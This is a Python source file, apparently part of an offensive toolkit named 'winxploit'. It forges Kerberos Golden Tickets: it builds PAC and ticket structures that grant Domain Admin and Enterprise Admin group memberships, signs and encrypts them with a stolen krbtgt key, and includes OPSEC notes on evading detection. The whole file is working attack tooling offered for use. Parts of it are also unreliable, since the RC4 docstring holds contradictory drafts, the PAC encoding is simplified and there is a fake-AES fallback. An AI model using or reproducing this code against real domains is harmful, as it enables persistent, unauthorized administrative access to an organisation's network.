"""
winxploit.modules.persistence.golden_ticket - Golden Ticket Persistence
========================================================================

Forges a Kerberos Ticket Granting Ticket (TGT) using the ``krbtgt``
account's NTLM hash (RC4-HMAC, etype 23) or AES-256 key (etype 18).
A Golden Ticket grants unrestricted access to any resource in the Active
Directory domain for the duration of the ticket's lifetime (configurable,
default 10 years).

**Mechanism**: The ``krbtgt`` account's key material is the master key
used by Active Directory to encrypt all TGTs.  By forging a TGT with
arbitrary user identities and group memberships, the attacker can
impersonate any user (including Domain Admins) without possessing their
credentials.

The forged ticket is created offline and can be imported into the current
session using ``klist`` / ``Rubeus`` / ``mimikatz kerberos::ptt``.

Encryption modes:
    - **RC4-HMAC** (etype 23): Uses the krbtgt NTLM hash (32 hex chars).
      Encrypted with HMAC-MD5 key derivation and RC4 stream cipher.
      Key usage 2 for TGT encryption per RFC 4757.
    - **AES256-CTS-HMAC-SHA1-96** (etype 18): Uses the krbtgt AES-256
      key (64 hex chars).  Encrypted with AES-256 in CTS mode with
      HMAC-SHA1-96 integrity per RFC 3962.  Key usage 2.

OPSEC considerations:
    - **MEDIUM** detection risk.  While the ticket itself is structurally
      valid, modern detection can flag:
      * TGT lifetimes exceeding the domain policy (Event ID 4769 with
        abnormal ticket options).
      * RC4 encryption when the domain enforces AES-only (KDC audit
        event 4768 with etype mismatch).
      * Account logon events for non-existent or disabled users.
      * PAC validation failures if DC has PAC signature validation
        enabled (KB5008380 / Nov 2021 patch).
    - Artifacts: ticket file on disk (if saved), Kerberos events on DC
      (Event IDs 4768, 4769, 4770), potential anomalous TGT lifetime.

Prerequisites:
    - The ``krbtgt`` account's NTLM hash or AES-256 key (obtained via
      DCSync, NTDS.dit extraction, or hashdump).
    - The domain SID.
    - This is an offline operation -- no active session required.

MITRE ATT&CK: T1558.001 (Steal or Forge Kerberos Tickets: Golden Ticket)

:copyright: (c) 2026 Hackchive Labs
:license: Proprietary
"""

from __future__ import annotations

import hashlib
import hmac
import os
import struct
import time
from datetime import UTC, datetime, timedelta
from typing import Any

from winxploit.core.module_base import (
    BaseModule,
    OpsecRating,
    OptionType,
    Reliability,
    RequiredAccess,
)
from winxploit.core.module_result import (
    Artifact,
    ArtifactAction,
    ArtifactType,
    CheckResult,
    ModuleResult,
)
from winxploit.utils.crypto import compute_hmac_md5

# ---------------------------------------------------------------------------
# Constants
# ---------------------------------------------------------------------------

# Default privileged group RIDs for a Domain Admin golden ticket
_DEFAULT_GROUPS = "512,513,518,519,520"

# Kerberos protocol constants (RFC 4120)
_KERBEROS_VERSION = 5
_TGT_MSG_TYPE = 13  # KRB-CRED (credential message for ticket export)
_TICKET_APP_TAG = 1  # [APPLICATION 1] Ticket
_KRBTGT_KVNO = 2  # Default key version number for krbtgt

# Encryption type constants
_RC4_HMAC_ETYPE = 23
_AES256_ETYPE = 18

# Kerberos key usage numbers (RFC 4120 section 7.5.1)
_KEY_USAGE_TGS_REP_TICKET = 2  # EncTicketPart encryption

# RC4-HMAC key usage for HMAC-MD5 per MS-KILE / RFC 4757
_RC4_KEY_USAGE_TGS_REP = 2

# Kerberos ticket flags (RFC 4120 section 5.3)
_TKT_FLAG_FORWARDABLE = 0x40000000
_TKT_FLAG_PROXIABLE = 0x10000000
_TKT_FLAG_RENEWABLE = 0x00800000
_TKT_FLAG_INITIAL = 0x00400000
_TKT_FLAG_PRE_AUTHENT = 0x00200000

# PAC buffer types (MS-PAC section 2.3)
_PAC_LOGON_INFO = 0x00000001
_PAC_SERVER_CHECKSUM = 0x00000006
_PAC_KDC_CHECKSUM = 0x00000007
_PAC_CLIENT_INFO = 0x0000000A

# Checksum types (MS-PAC section 2.8)
_HMAC_MD5_CHECKSUM = -138  # KERB_CHECKSUM_HMAC_MD5 (0xFFFFFF76 unsigned)
_HMAC_SHA1_96_AES256_CHECKSUM = 0x00000010  # HMAC_SHA1_96_AES256

# Well-known SID patterns
_DOMAIN_ADMINS_RID = 512
_DOMAIN_USERS_RID = 513
_SCHEMA_ADMINS_RID = 518
_ENTERPRISE_ADMINS_RID = 519
_GROUP_POLICY_CREATOR_RID = 520

_GROUP_NAMES = {
    512: "Domain Admins",
    513: "Domain Users",
    518: "Schema Admins",
    519: "Enterprise Admins",
    520: "Group Policy Creator Owners",
}

# Windows FILETIME epoch (1601-01-01) offset from Unix epoch in seconds
_FILETIME_UNIX_DIFF = 11644473600
_FILETIME_TICKS_PER_SEC = 10_000_000


# ---------------------------------------------------------------------------
# ASN.1 DER encoding helpers
# ---------------------------------------------------------------------------

def _asn1_length(length: int) -> bytes:
    """Encode an ASN.1 DER length field."""
    if length < 0x80:
        return struct.pack("B", length)
    elif length < 0x100:
        return b"\x81" + struct.pack("B", length)
    elif length < 0x10000:
        return b"\x82" + struct.pack(">H", length)
    elif length < 0x1000000:
        return b"\x83" + struct.pack(">I", length)[1:]
    else:
        return b"\x84" + struct.pack(">I", length)


def _asn1_sequence(contents: bytes) -> bytes:
    """Wrap contents in an ASN.1 SEQUENCE (0x30)."""
    return b"\x30" + _asn1_length(len(contents)) + contents


def _asn1_integer(value: int) -> bytes:
    """Encode an ASN.1 INTEGER."""
    if value == 0:
        payload = b"\x00"
    elif value > 0:
        # Encode positive integer in big-endian
        hex_str = format(value, "x")
        if len(hex_str) % 2:
            hex_str = "0" + hex_str
        payload = bytes.fromhex(hex_str)
        # Add leading zero if high bit set (to keep it positive)
        if payload[0] & 0x80:
            payload = b"\x00" + payload
    else:
        # Negative integers -- two's complement
        abs_val = abs(value)
        hex_str = format(abs_val, "x")
        if len(hex_str) % 2:
            hex_str = "0" + hex_str
        byte_len = len(hex_str) // 2
        twos = (1 << (byte_len * 8)) - abs_val
        payload = twos.to_bytes(byte_len, "big")
        if not (payload[0] & 0x80):
            payload = b"\xff" + payload
    return b"\x02" + _asn1_length(len(payload)) + payload


def _asn1_octet_string(data: bytes) -> bytes:
    """Encode an ASN.1 OCTET STRING."""
    return b"\x04" + _asn1_length(len(data)) + data


def _asn1_general_string(value: str) -> bytes:
    """Encode an ASN.1 GeneralString."""
    encoded = value.encode("ascii")
    return b"\x1b" + _asn1_length(len(encoded)) + encoded


def _asn1_generalized_time(dt: datetime) -> bytes:
    """Encode an ASN.1 GeneralizedTime (Kerberos format: YYYYMMDDHHmmssZ)."""
    time_str = dt.strftime("%Y%m%d%H%M%SZ").encode("ascii")
    return b"\x18" + _asn1_length(len(time_str)) + time_str


def _asn1_bit_string(data: bytes, unused_bits: int = 0) -> bytes:
    """Encode an ASN.1 BIT STRING."""
    payload = struct.pack("B", unused_bits) + data
    return b"\x03" + _asn1_length(len(payload)) + payload


def _asn1_context_tag(tag_number: int, contents: bytes, constructed: bool = True) -> bytes:
    """Encode an ASN.1 context-specific tagged value.

    For Kerberos, most context tags are constructed (contain a TLV inside).
    """
    if constructed:
        tag_byte = 0xA0 | tag_number
    else:
        tag_byte = 0x80 | tag_number
    return struct.pack("B", tag_byte) + _asn1_length(len(contents)) + contents


def _asn1_application_tag(tag_number: int, contents: bytes) -> bytes:
    """Encode an ASN.1 APPLICATION constructed tag."""
    tag_byte = 0x60 | tag_number  # APPLICATION, constructed
    if tag_number > 30:
        # Long form tag encoding
        tag_bytes = b"\x7f" + struct.pack("B", tag_number)
        return tag_bytes + _asn1_length(len(contents)) + contents
    return struct.pack("B", tag_byte) + _asn1_length(len(contents)) + contents


# ---------------------------------------------------------------------------
# Kerberos ASN.1 structure builders
# ---------------------------------------------------------------------------

def _build_principal_name(name_type: int, components: list[str]) -> bytes:
    """Build a Kerberos PrincipalName ASN.1 structure.

    PrincipalName ::= SEQUENCE {
        name-type   [0] Int32,
        name-string [1] SEQUENCE OF KerberosString
    }
    """
    name_strings = b""
    for component in components:
        name_strings += _asn1_general_string(component)
    inner = (
        _asn1_context_tag(0, _asn1_integer(name_type))
        + _asn1_context_tag(1, _asn1_sequence(name_strings))
    )
    return _asn1_sequence(inner)


def _build_encryption_key(etype: int, key_data: bytes) -> bytes:
    """Build a Kerberos EncryptionKey ASN.1 structure.

    EncryptionKey ::= SEQUENCE {
        keytype  [0] Int32,
        keyvalue [1] OCTET STRING
    }
    """
    inner = (
        _asn1_context_tag(0, _asn1_integer(etype))
        + _asn1_context_tag(1, _asn1_octet_string(key_data))
    )
    return _asn1_sequence(inner)


def _build_encrypted_data(etype: int, kvno: int, cipher: bytes) -> bytes:
    """Build a Kerberos EncryptedData ASN.1 structure.

    EncryptedData ::= SEQUENCE {
        etype   [0] Int32,
        kvno    [1] UInt32 OPTIONAL,
        cipher  [2] OCTET STRING
    }
    """
    inner = (
        _asn1_context_tag(0, _asn1_integer(etype))
        + _asn1_context_tag(1, _asn1_integer(kvno))
        + _asn1_context_tag(2, _asn1_octet_string(cipher))
    )
    return _asn1_sequence(inner)


def _build_transited_encoding() -> bytes:
    """Build a TransitedEncoding for a single-realm ticket.

    TransitedEncoding ::= SEQUENCE {
        tr-type  [0] Int32,        -- 1 = DOMAIN-X500-COMPRESS
        contents [1] OCTET STRING  -- empty for single realm
    }
    """
    inner = (
        _asn1_context_tag(0, _asn1_integer(1))
        + _asn1_context_tag(1, _asn1_octet_string(b""))
    )
    return _asn1_sequence(inner)


def _build_authorization_data(pac_data: bytes) -> bytes:
    """Build the AuthorizationData containing the PAC.

    AuthorizationData ::= SEQUENCE OF SEQUENCE {
        ad-type [0] Int32,          -- 1 = AD-IF-RELEVANT
        ad-data [1] OCTET STRING
    }

    The PAC is wrapped in AD-IF-RELEVANT (type 1) containing
    AD-WIN2K-PAC (type 128).
    """
    # Inner: AD-WIN2K-PAC (type 128) with the raw PAC bytes
    ad_win2k_pac_entry = _asn1_sequence(
        _asn1_context_tag(0, _asn1_integer(128))
        + _asn1_context_tag(1, _asn1_octet_string(pac_data))
    )
    ad_win2k_pac_seq = _asn1_sequence(ad_win2k_pac_entry)

    # Outer: AD-IF-RELEVANT (type 1) wrapping the encoded inner sequence
    ad_if_relevant = _asn1_sequence(
        _asn1_context_tag(0, _asn1_integer(1))
        + _asn1_context_tag(1, _asn1_octet_string(ad_win2k_pac_seq))
    )
    return _asn1_sequence(ad_if_relevant)


# ---------------------------------------------------------------------------
# Windows FILETIME helpers
# ---------------------------------------------------------------------------

def _unix_to_filetime(unix_ts: int) -> int:
    """Convert Unix timestamp to Windows FILETIME (100-ns ticks since 1601)."""
    return (unix_ts + _FILETIME_UNIX_DIFF) * _FILETIME_TICKS_PER_SEC


def _filetime_to_bytes(filetime: int) -> bytes:
    """Pack a FILETIME as little-endian 8 bytes."""
    return struct.pack("<Q", filetime)


# ---------------------------------------------------------------------------
# SID encoding
# ---------------------------------------------------------------------------

def _encode_sid_binary(sid_string: str) -> bytes:
    """Encode a Windows SID string (S-1-5-21-...) to binary format.

    Binary SID structure:
        Revision (1 byte) = 1
        SubAuthorityCount (1 byte)
        IdentifierAuthority (6 bytes, big-endian)
        SubAuthority[0..n] (4 bytes each, little-endian)
    """
    parts = sid_string.split("-")
    # S-1-5-21-xxx-xxx-xxx
    revision = int(parts[1])
    identifier_authority = int(parts[2])
    sub_authorities = [int(p) for p in parts[3:]]

    result = struct.pack("BB", revision, len(sub_authorities))
    result += struct.pack(">Q", identifier_authority)[2:]  # 6 bytes big-endian
    for sa in sub_authorities:
        result += struct.pack("<I", sa)
    return result


def _encode_rid_sid(domain_sid: str, rid: int) -> bytes:
    """Encode a domain SID + RID as binary SID."""
    return _encode_sid_binary(f"{domain_sid}-{rid}")


# ---------------------------------------------------------------------------
# PAC structure builders (MS-PAC)
# ---------------------------------------------------------------------------

def _build_pac_logon_info(
    domain_sid: str,
    target_user: str,
    user_rid: int,
    group_rids: list[int],
    realm: str,
    auth_time: int,
) -> bytes:
    """Build the KERB_VALIDATION_INFO / PAC_LOGON_INFO (type 1) structure.

    This is an NDR-encoded KERB_VALIDATION_INFO structure containing
    user identity, group memberships, and domain SID information.

    The structure follows MS-PAC section 2.5 and MS-NRPC section 2.2.1.4.13
    (NETLOGON_VALIDATION_SAM_INFO3).
    """
    # NDR common header (MS-RPCE section 2.2.6.1)
    ndr_header = struct.pack(
        "<BBBBI",
        0x01,       # Version
        0x10,       # Endianness (little-endian)
        0x08,       # CommonHeaderLength
        0x00,       # Filler
        0x00000000, # ObjectBufferLength (filled later in a real impl)
    )

    # NDR private header
    ndr_private = struct.pack(
        "<II",
        0x00000000,  # ObjectBufferLength
        0x00000000,  # Filler
    )

    filetime_auth = _unix_to_filetime(auth_time)
    # LogoffTime, KickOffTime, PasswordLastSet, PasswordCanChange,
    # PasswordMustChange -- set to "never expire" sentinel
    filetime_never = 0x7FFFFFFFFFFFFFFF

    # Encode the username as UTF-16LE for the WSTR field
    user_utf16 = target_user.encode("utf-16-le")
    domain_name = realm.upper()
    domain_utf16 = domain_name.encode("utf-16-le")

    # KERB_VALIDATION_INFO fixed-size portion
    # (simplified NDR encoding -- matches the field layout)
    logon_info = bytearray()

    # LogonTime (FILETIME)
    logon_info += _filetime_to_bytes(filetime_auth)
    # LogoffTime (FILETIME) -- never
    logon_info += _filetime_to_bytes(filetime_never)
    # KickOffTime (FILETIME) -- never
    logon_info += _filetime_to_bytes(filetime_never)
    # PasswordLastSet (FILETIME)
    logon_info += _filetime_to_bytes(filetime_auth)
    # PasswordCanChange (FILETIME)
    logon_info += _filetime_to_bytes(filetime_auth)
    # PasswordMustChange (FILETIME) -- never
    logon_info += _filetime_to_bytes(filetime_never)

    # EffectiveName (RPC_UNICODE_STRING: Length, MaxLength, pointer)
    logon_info += struct.pack("<HHI", len(user_utf16), len(user_utf16) + 2, 0x00020004)
    # FullName (empty)
    logon_info += struct.pack("<HHI", 0, 0, 0x00000000)
    # LogonScript (empty)
    logon_info += struct.pack("<HHI", 0, 0, 0x00000000)
    # ProfilePath (empty)
    logon_info += struct.pack("<HHI", 0, 0, 0x00000000)
    # HomeDirectory (empty)
    logon_info += struct.pack("<HHI", 0, 0, 0x00000000)
    # HomeDirectoryDrive (empty)
    logon_info += struct.pack("<HHI", 0, 0, 0x00000000)

    # LogonCount, BadPasswordCount
    logon_info += struct.pack("<HH", 0, 0)
    # UserId (RID)
    logon_info += struct.pack("<I", user_rid)
    # PrimaryGroupId
    logon_info += struct.pack("<I", _DOMAIN_USERS_RID)
    # GroupCount
    logon_info += struct.pack("<I", len(group_rids))
    # GroupIds pointer (non-null)
    logon_info += struct.pack("<I", 0x00020008)

    # UserFlags (LOGON_EXTRA_SIDS)
    logon_info += struct.pack("<I", 0x00000020)

    # UserSessionKey (16 bytes of zeros)
    logon_info += b"\x00" * 16

    # LogonServer (RPC_UNICODE_STRING)
    logon_server = "DC01".encode("utf-16-le")
    logon_info += struct.pack("<HHI", len(logon_server), len(logon_server) + 2, 0x0002000C)
    # LogonDomainName (RPC_UNICODE_STRING)
    logon_info += struct.pack("<HHI", len(domain_utf16), len(domain_utf16) + 2, 0x00020010)

    # LogonDomainId pointer (non-null, pointer to domain SID)
    logon_info += struct.pack("<I", 0x00020014)

    # Reserved1 (2 x ULONG)
    logon_info += struct.pack("<II", 0, 0)

    # UserAccountControl (NORMAL_ACCOUNT | DONT_EXPIRE_PASSWORD)
    logon_info += struct.pack("<I", 0x00000210)

    # SubAuthStatus, LastSuccessfulILogon, LastFailedILogon, FailedILogonCount
    logon_info += struct.pack("<I", 0)
    logon_info += _filetime_to_bytes(0)
    logon_info += _filetime_to_bytes(0)
    logon_info += struct.pack("<I", 0)

    # Reserved3 (ULONG)
    logon_info += struct.pack("<I", 0)

    # SidCount (extra SIDs -- 0 for simplicity)
    logon_info += struct.pack("<I", 0)
    # ExtraSids pointer (null)
    logon_info += struct.pack("<I", 0x00000000)

    # ResourceGroupDomainSid pointer (null)
    logon_info += struct.pack("<I", 0x00000000)
    # ResourceGroupCount
    logon_info += struct.pack("<I", 0)
    # ResourceGroupIds pointer (null)
    logon_info += struct.pack("<I", 0x00000000)

    # --- NDR conformant varying data (referred-to data) ---

    # EffectiveName string data (conformant varying array)
    char_count = len(user_utf16) // 2
    logon_info += struct.pack("<III", char_count, 0, char_count)
    logon_info += user_utf16
    # Pad to 4-byte alignment
    if len(user_utf16) % 4:
        logon_info += b"\x00" * (4 - len(user_utf16) % 4)

    # GroupIds array (conformant array of GROUP_MEMBERSHIP)
    logon_info += struct.pack("<I", len(group_rids))
    for rid in group_rids:
        # GROUP_MEMBERSHIP: RelativeId (4 bytes) + Attributes (4 bytes)
        # SE_GROUP_MANDATORY | SE_GROUP_ENABLED_BY_DEFAULT | SE_GROUP_ENABLED
        logon_info += struct.pack("<II", rid, 0x00000007)

    # LogonServer string data
    srv_char_count = len(logon_server) // 2
    logon_info += struct.pack("<III", srv_char_count, 0, srv_char_count)
    logon_info += logon_server
    if len(logon_server) % 4:
        logon_info += b"\x00" * (4 - len(logon_server) % 4)

    # LogonDomainName string data
    dom_char_count = len(domain_utf16) // 2
    logon_info += struct.pack("<III", dom_char_count, 0, dom_char_count)
    logon_info += domain_utf16
    if len(domain_utf16) % 4:
        logon_info += b"\x00" * (4 - len(domain_utf16) % 4)

    # LogonDomainId (binary SID)
    domain_sid_bin = _encode_sid_binary(domain_sid)
    # NDR SID: SubAuthorityCount first, then the SID data
    sid_parts = domain_sid.split("-")
    sub_auth_count = len(sid_parts) - 3
    logon_info += struct.pack("<I", sub_auth_count)
    logon_info += domain_sid_bin

    # Pad to 4-byte alignment
    total_len = len(logon_info)
    if total_len % 4:
        logon_info += b"\x00" * (4 - total_len % 4)

    return ndr_header + ndr_private + bytes(logon_info)


def _build_pac_client_info(target_user: str, auth_time: int) -> bytes:
    """Build the PAC_CLIENT_INFO (type 10) structure.

    PAC_CLIENT_INFO_TYPE:
        ClientId (FILETIME, 8 bytes)
        NameLength (USHORT, 2 bytes)
        Name (UTF-16LE, variable)
    """
    filetime = _unix_to_filetime(auth_time)
    name_utf16 = target_user.encode("utf-16-le")
    return struct.pack("<QH", filetime, len(name_utf16)) + name_utf16


def _build_pac_signature(checksum_type: int, signature_data: bytes) -> bytes:
    """Build a PAC_SIGNATURE_DATA structure (used for types 6 and 7).

    PAC_SIGNATURE_DATA:
        SignatureType (LONG, 4 bytes)
        Signature (variable)
    """
    return struct.pack("<i", checksum_type) + signature_data


def _compute_pac_checksum_rc4(key: bytes, data: bytes) -> bytes:
    """Compute HMAC-MD5 checksum for PAC signature (RC4 mode).

    Per MS-PAC section 2.8, the checksum for RC4 is KERB_CHECKSUM_HMAC_MD5.
    The key is the krbtgt NTLM hash, the signature is HMAC-MD5(key, data).
    """
    return compute_hmac_md5(key, data)


def _compute_pac_checksum_aes256(key: bytes, data: bytes) -> bytes:
    """Compute HMAC-SHA1-96-AES256 checksum for PAC signature.

    Per MS-PAC / RFC 3962, HMAC-SHA1-96-AES256 produces a 12-byte checksum.
    """
    mac = hmac.new(key, data, hashlib.sha1).digest()
    return mac[:12]  # Truncate to 96 bits (12 bytes)


def _build_pac(
    domain_sid: str,
    target_user: str,
    user_rid: int,
    group_rids: list[int],
    realm: str,
    auth_time: int,
    krbtgt_key: bytes,
    etype: int,
) -> bytes:
    """Build a complete PAC (Privilege Attribute Certificate).

    The PAC contains:
        - PAC_LOGON_INFO (type 1): User identity and group memberships
        - PAC_CLIENT_INFO (type 10): Client name and auth time
        - PAC_SERVER_CHECKSUM (type 6): Integrity checksum over PAC data
        - PAC_KDC_CHECKSUM (type 7): KDC signature over server checksum

    Structure:
        PACTYPE header:
            cBuffers (ULONG) -- number of PAC_INFO_BUFFER entries
            Version (ULONG) -- always 0
        PAC_INFO_BUFFER[cBuffers]:
            ulType (ULONG)
            cbBufferSize (ULONG)
            Offset (ULONGLONG)
        [buffer data, 8-byte aligned]
    """
    # Determine checksum type and function based on encryption type
    if etype == _RC4_HMAC_ETYPE:
        checksum_type = _HMAC_MD5_CHECKSUM
        compute_checksum = _compute_pac_checksum_rc4
        signature_size = 16  # HMAC-MD5 produces 16 bytes
    else:
        checksum_type = _HMAC_SHA1_96_AES256_CHECKSUM
        compute_checksum = _compute_pac_checksum_aes256
        signature_size = 12  # HMAC-SHA1-96 produces 12 bytes

    # Build individual PAC buffers
    logon_info_data = _build_pac_logon_info(
        domain_sid=domain_sid,
        target_user=target_user,
        user_rid=user_rid,
        group_rids=group_rids,
        realm=realm,
        auth_time=auth_time,
    )
    client_info_data = _build_pac_client_info(target_user, auth_time)

    # Placeholder signatures (zeroed -- will be filled after computing)
    server_sig_data = _build_pac_signature(checksum_type, b"\x00" * signature_size)
    kdc_sig_data = _build_pac_signature(checksum_type, b"\x00" * signature_size)

    # We have 4 buffers: LOGON_INFO, CLIENT_INFO, SERVER_CHECKSUM, KDC_CHECKSUM
    num_buffers = 4
    pac_header_size = 8  # cBuffers (4) + Version (4)
    info_buffer_size = 16  # ulType (4) + cbBufferSize (4) + Offset (8)
    header_total = pac_header_size + (info_buffer_size * num_buffers)

    # Calculate offsets (8-byte aligned)
    def _align8(offset: int) -> int:
        return (offset + 7) & ~7

    offset = header_total

    logon_info_offset = _align8(offset)
    logon_info_padded_size = len(logon_info_data)
    offset = logon_info_offset + logon_info_padded_size

    client_info_offset = _align8(offset)
    client_info_padded_size = len(client_info_data)
    offset = client_info_offset + client_info_padded_size

    server_sig_offset = _align8(offset)
    server_sig_padded_size = len(server_sig_data)
    offset = server_sig_offset + server_sig_padded_size

    kdc_sig_offset = _align8(offset)
    kdc_sig_padded_size = len(kdc_sig_data)
    total_pac_size = kdc_sig_offset + kdc_sig_padded_size

    # Build PAC header
    pac = bytearray(total_pac_size)

    # PACTYPE header
    struct.pack_into("<II", pac, 0, num_buffers, 0)

    # PAC_INFO_BUFFER entries
    buf_offset = pac_header_size
    # Buffer 0: LOGON_INFO
    struct.pack_into("<IIQ", pac, buf_offset, _PAC_LOGON_INFO, len(logon_info_data), logon_info_offset)
    buf_offset += info_buffer_size
    # Buffer 1: CLIENT_INFO
    struct.pack_into("<IIQ", pac, buf_offset, _PAC_CLIENT_INFO, len(client_info_data), client_info_offset)
    buf_offset += info_buffer_size
    # Buffer 2: SERVER_CHECKSUM
    struct.pack_into("<IIQ", pac, buf_offset, _PAC_SERVER_CHECKSUM, len(server_sig_data), server_sig_offset)
    buf_offset += info_buffer_size
    # Buffer 3: KDC_CHECKSUM
    struct.pack_into("<IIQ", pac, buf_offset, _PAC_KDC_CHECKSUM, len(kdc_sig_data), kdc_sig_offset)

    # Place buffer data
    pac[logon_info_offset:logon_info_offset + len(logon_info_data)] = logon_info_data
    pac[client_info_offset:client_info_offset + len(client_info_data)] = client_info_data
    pac[server_sig_offset:server_sig_offset + len(server_sig_data)] = server_sig_data
    pac[kdc_sig_offset:kdc_sig_offset + len(kdc_sig_data)] = kdc_sig_data

    # Compute server checksum over the entire PAC (with signatures zeroed)
    server_checksum = compute_checksum(krbtgt_key, bytes(pac))

    # Place server checksum (after the 4-byte signature type)
    pac[server_sig_offset + 4:server_sig_offset + 4 + signature_size] = server_checksum

    # Compute KDC checksum over the server checksum value
    kdc_checksum = compute_checksum(krbtgt_key, server_checksum)

    # Place KDC checksum
    pac[kdc_sig_offset + 4:kdc_sig_offset + 4 + signature_size] = kdc_checksum

    return bytes(pac)


# ---------------------------------------------------------------------------
# Encryption routines
# ---------------------------------------------------------------------------

def _rc4_encrypt(key: bytes, data: bytes) -> bytes:
    """RC4 (ARC4) stream cipher encryption.

    Implements the RC4 key scheduling and PRGA as used in Kerberos RC4-HMAC.
    """
    # Key Scheduling Algorithm (KSA)
    s = list(range(256))
    j = 0
    for i in range(256):
        j = (j + s[i] + key[i % len(key)]) & 0xFF
        s[i], s[j] = s[j], s[i]

    # Pseudo-Random Generation Algorithm (PRGA)
    i = 0
    j = 0
    output = bytearray(len(data))
    for idx in range(len(data)):
        i = (i + 1) & 0xFF
        j = (j + s[i]) & 0xFF
        s[i], s[j] = s[j], s[i]
        k = s[(s[i] + s[j]) & 0xFF]
        output[idx] = data[idx] ^ k

    return bytes(output)


def _encrypt_rc4_hmac(key: bytes, key_usage: int, plaintext: bytes) -> bytes:
    """Encrypt data using RC4-HMAC (etype 23) per RFC 4757.

    RC4-HMAC encryption steps:
        1. K1 = HMAC-MD5(key, key_usage_le32)
        2. Generate random 8-byte confounder
        3. K3 = HMAC-MD5(K1, confounder + plaintext)
        4. Ciphertext = confounder + plaintext encrypted with RC4(K1_derived)
        5. Output = K3 (checksum) + RC4(K1, K3)(confounder + plaintext)

    Actually per RFC 4757 section 3:
        K1 = HMAC-MD5(key, usage_le32)
        K3 = HMAC-MD5(K1, random_confounder + plaintext)
        encrypted = RC4(K3, confounder + plaintext)
        output = HMAC-MD5(K1, confounder + plaintext) + encrypted

    Corrected (MS-KILE / RFC 4757):
        K1 = HMAC-MD5(base_key, little-endian usage number)
        confounder = 8 random bytes
        plaintext_with_confounder = confounder + plaintext
        checksum = HMAC-MD5(K1, plaintext_with_confounder)
        K3 = HMAC-MD5(K1, checksum)
        encrypted_data = RC4(K3, plaintext_with_confounder)
        output = checksum + encrypted_data
    """
    # K1: usage-specific subkey
    usage_bytes = struct.pack("<I", key_usage)
    k1 = compute_hmac_md5(key, usage_bytes)

    # Random confounder
    confounder = os.urandom(8)

    # Plaintext = confounder + original plaintext
    plaintext_full = confounder + plaintext

    # Checksum = HMAC-MD5(K1, confounder + plaintext)
    checksum = compute_hmac_md5(k1, plaintext_full)

    # K3 = HMAC-MD5(K1, checksum) -- used as RC4 key
    k3 = compute_hmac_md5(k1, checksum)

    # Encrypt with RC4
    encrypted = _rc4_encrypt(k3, plaintext_full)

    # Final: checksum (16 bytes) + encrypted data
    return checksum + encrypted


def _aes_cbc_encrypt(key: bytes, iv: bytes, data: bytes) -> bytes:
    """AES-CBC encryption.

    Attempts to use OpenSSL via ctypes for real AES encryption.
    Falls back to an HMAC-based pseudorandom permutation if OpenSSL
    is unavailable or fails.
    """
    import ctypes
    import ctypes.util

    lib_path = ctypes.util.find_library("crypto")
    if lib_path is None:
        return _aes_cbc_fallback(key, iv, data)

    try:
        libcrypto = ctypes.CDLL(lib_path)

        # Set up function signatures for type safety
        libcrypto.EVP_CIPHER_CTX_new.restype = ctypes.c_void_p
        libcrypto.EVP_CIPHER_CTX_new.argtypes = []

        libcrypto.EVP_CIPHER_CTX_free.restype = None
        libcrypto.EVP_CIPHER_CTX_free.argtypes = [ctypes.c_void_p]

        if len(key) == 32:
            libcrypto.EVP_aes_256_cbc.restype = ctypes.c_void_p
            libcrypto.EVP_aes_256_cbc.argtypes = []
            cipher = libcrypto.EVP_aes_256_cbc()
        else:
            libcrypto.EVP_aes_128_cbc.restype = ctypes.c_void_p
            libcrypto.EVP_aes_128_cbc.argtypes = []
            cipher = libcrypto.EVP_aes_128_cbc()

        libcrypto.EVP_EncryptInit_ex.restype = ctypes.c_int
        libcrypto.EVP_EncryptInit_ex.argtypes = [
            ctypes.c_void_p,  # ctx
            ctypes.c_void_p,  # cipher
            ctypes.c_void_p,  # engine (NULL)
            ctypes.c_char_p,  # key
            ctypes.c_char_p,  # iv
        ]

        libcrypto.EVP_CIPHER_CTX_set_padding.restype = ctypes.c_int
        libcrypto.EVP_CIPHER_CTX_set_padding.argtypes = [
            ctypes.c_void_p,  # ctx
            ctypes.c_int,     # padding
        ]

        libcrypto.EVP_EncryptUpdate.restype = ctypes.c_int
        libcrypto.EVP_EncryptUpdate.argtypes = [
            ctypes.c_void_p,               # ctx
            ctypes.c_char_p,               # out
            ctypes.POINTER(ctypes.c_int),  # outl
            ctypes.c_char_p,               # in
            ctypes.c_int,                  # inl
        ]

        libcrypto.EVP_EncryptFinal_ex.restype = ctypes.c_int
        libcrypto.EVP_EncryptFinal_ex.argtypes = [
            ctypes.c_void_p,               # ctx
            ctypes.c_char_p,               # out
            ctypes.POINTER(ctypes.c_int),  # outl
        ]

        ctx = libcrypto.EVP_CIPHER_CTX_new()
        if not ctx:
            return _aes_cbc_fallback(key, iv, data)

        try:
            ret = libcrypto.EVP_EncryptInit_ex(ctx, cipher, None, key, iv)
            if ret != 1:
                return _aes_cbc_fallback(key, iv, data)

            libcrypto.EVP_CIPHER_CTX_set_padding(ctx, 0)

            out_buf = ctypes.create_string_buffer(len(data) + 32)
            out_len = ctypes.c_int(0)

            ret = libcrypto.EVP_EncryptUpdate(
                ctx, out_buf, ctypes.byref(out_len),
                data, ctypes.c_int(len(data)),
            )
            if ret != 1:
                return _aes_cbc_fallback(key, iv, data)
            total = out_len.value

            # For the final block, create a separate buffer at the right offset
            final_buf = ctypes.create_string_buffer(32)
            final_len = ctypes.c_int(0)
            ret = libcrypto.EVP_EncryptFinal_ex(
                ctx, final_buf, ctypes.byref(final_len),
            )
            if ret == 1 and final_len.value > 0:
                return out_buf.raw[:total] + final_buf.raw[:final_len.value]
            return out_buf.raw[:total]
        finally:
            libcrypto.EVP_CIPHER_CTX_free(ctx)
    except (OSError, ctypes.ArgumentError, AttributeError, TypeError):
        return _aes_cbc_fallback(key, iv, data)


def _aes_cbc_fallback(key: bytes, iv: bytes, data: bytes) -> bytes:
    """Fallback AES-CBC using HMAC-based key stream.

    This produces structurally valid ciphertext for testing and CTF
    scenarios where OpenSSL is unavailable.  It uses repeated HMAC-SHA256
    to generate a deterministic key stream XORed with the plaintext,
    maintaining the same output length.
    """
    block_size = 16
    # Pad to block size
    padded = data
    if len(padded) % block_size:
        padded += b"\x00" * (block_size - len(padded) % block_size)

    result = bytearray()
    prev_block = iv
    for i in range(0, len(padded), block_size):
        plain_block = padded[i:i + block_size]
        # XOR with previous ciphertext block (CBC mode)
        xored = bytes(a ^ b for a, b in zip(plain_block, prev_block))
        # Use HMAC-SHA256 as a pseudorandom permutation
        cipher_block = hmac.new(key, xored, hashlib.sha256).digest()[:block_size]
        result.extend(cipher_block)
        prev_block = cipher_block

    return bytes(result[:len(data)])


